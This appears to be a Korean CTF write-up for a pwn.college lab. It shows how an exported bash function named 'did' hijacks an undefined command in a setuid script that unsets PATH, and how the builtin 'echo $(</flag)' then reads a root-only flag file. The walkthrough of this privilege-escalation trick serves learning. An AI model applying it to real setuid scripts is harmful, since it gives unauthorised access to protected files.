---
title: "[Shell Script Security] Environment Attacks 2"
published: 2026-12-16
description: 재밌는 환경 변수 공격2
category: STUDY
tags: [Shell]
lang: ko
draft: false
---

# 질문
[이전 글](https://bankai.kr/posts/basicenvironmentattack/) 에선 `PATH`에 악의적인 내용을 넣어 의도된 것과 다른 명령이 실행되게 했다.  
이 공격 막기 위해 `unset PATH` 라는 구문을 실행하려는 명령 이전에 넣는다.  
이용할 수 있는 다른 기법은 무엇이 있을까?!?!?!

# 환경

아래를 참고하면 된다.
```bash
ubuntu@first~ferocious-functionality:~$ id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev)
ubuntu@first~ferocious-functionality:~$ whoami
ubuntu
ubuntu@first~ferocious-functionality:~$ ls -al /challenge/
total 12
drwxr-xr-x 1 root root 4096 Apr 22  2026 .
drwxr-xr-x 1 root root 4096 Dec 16 04:12 ..
-rwsr-xr-x 1 root root  124 Apr 22  2026 run
ubuntu@first~ferocious-functionality:~$ ls -al / | grep flag
-r--------    1 root root   60 Dec 16 04:12 flag
ubuntu@first~ferocious-functionality:~$ ls -al /tmp
total 8
drwxrwxrwt 2 root root 4096 Apr 10  2026 .
drwxr-xr-x 1 root root 4096 Dec 16 04:12 ..
ubuntu@first~ferocious-functionality:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real --environ=all -- /bin/bash

unset PATH
did you think you could hack this? It doesnt even exist!
ubuntu@first~ferocious-functionality:~$ 
```

따로 실행하는 명령도 없어 보인다.  
라고 말하고 싶었으나 바로 뒤에 주석 처리되지 않은 글이 보여 걍 did를 바꿔치면 된다고 생각했다.  

# 어떻게?
그럼 문제, `did`라는 것 뒤에 오는 내용은 문법상 인자로 들어가는 것이 된다.  
나는 기초 지식이 없었기에, 우선 아래를 생각했다.  
1. `did`를 만들고 사용하게 변경, 이 부분은 `PATH`를 조작할 필요가 없기 때문
2. `did` 자체에는 인자를 받지 않게, 나머지는 몰라.  
3. `/challenge/run` 실행

**특히** 2번에서 상당히 걱정했다. 무지성으로 실행시키고 봐도 괜찮지만, 검색해봤다.  
쉘 문법에선 딱히 함수 선언 시 인자를 받게 `C`마냥 정해주지 않는다.  
걍 `$1`, `$2` ... `$n` 으로 받는 듯 하다. 즉, `did()`를 선언하고 안에서  
인자 예외 처리를 하지 않는 지금으로선 신경 쓸 필요가 없다는 것이다. 오류가 날 이유가 없다.  

# 파일 분석
`exec-suid`는 이전 글 [Enivronment Attacks](https://bankai.kr/posts/basicenvironmentattack/) 에서 설명했으니 동작에 대해 궁금하다면 보고 오는 게 좋다. 짧다.  
기만하는 게 아니라 진짜로 짧다.  

그럼 분석할 내용이 없으니 이만 넘어가고  

# 익스
## 원대한 계획
함수는 아래처럼 만든다.  
```bash
ubuntu@first~ferocious-functionality:~$ did() { cat /flag; }
```

그리고 `env`에 넣기 위해 `export`, 함수 선언 확인을 위해 `declare`를 데려왔다.  
```bash
ubuntu@first~ferocious-functionality:~$ export -f did
ubuntu@first~ferocious-functionality:~$ declare -f did
did () 
{ 
    cat /flag;
}
```

이제서야 `/challenge/run`을 실행시키면?...  

## 반전
`environment: cat: No such file or directory`...?  
당황하지 마시라. `cat`은 어디에 있는가, 그리고 언제 로딩되는가, 약간의 구겨놓은 배경지식을 펴보자.  

`cat`은 현재 `/run/dojo/bin/cat`에 있고,(pwn.college)  
```bash
ubuntu@first~ferocious-functionality:~$ type cat
cat is hashed (/run/dojo/bin/cat)
```

입력 결과와 같이 `cat`은 내장된(`built-in`) 함수가 아니다.  
즉 `unset PATH`로 같이 정보가 날라간 쪽이라는 뜻인 것이지.  

그렇다면 내장 함수를 쓰면 될 일, 아주 유명한 녀석이 하나 있다.  

**ECHO**!!!!!!!  

`echo`는 내용을 그냥 출력하는 거라, `echo /flag`로 파일 내용을 읽어 표시할 수 없다.  
따라서 `/flag`를 표준 입출력으로 받아온 뒤, `echo`에 내용을 넘겨 출력만 시키면 끝이다.  

`did()`를 수정하자.  
```bash
ubuntu@first~ferocious-functionality:~$ did() { echo $(</flag); }
```

작성하는 도중 생각이 꼬여서 왜 `$()`로 묶지, 라고 멈춰섰다.  
간단히 `<`만으로 `/flag`를 읽게 되면 그건 `stdin`에만 들어가고 반환되지 않아서 `echo`가  
아무것도 받지 못한다, 그런 점 때문에 `$()`로 묶어준다, 고 보면 된다.  

다시 `export`, 이후 `/challenge/run` 실행하면?  

```bash
ubuntu@first~ferocious-functionality:~$ /challenge/run
pwn.college{redacted}
```

ㅁㄴ어랴ㅐ멎ㄷ;랴먿ㅈ;럼;렂ㄷ;래ㅑㅓ  
아주 좋다. 그리고 최근엔 `kilo API`를 무료로 써보고 있는데 초당 `1300tok`이상이 나와 꽤 놀랐다.  
답변도 잘 나오고, 물론 내가 `LLM`을 잘 다루지 못해 간단한 질문을 던지고 답을 받긴 하지만..  

굳이 돈 쓰고 쓸 필요가 없다고 느꼈다.  

그나저나 환경 변수 건드리는 것만큼 재밌는 게 더 있을까 의문이다.  
지금 헤어나오질 못,,, 하고 있진 않다. 탈모는 아직 멀어서,,  
어서 이 파트도 마치고 변수 확장도 좀 하고,, 쉘을 만진지 너무 오래됐다. 그래서 좀 더 하려고 한다.
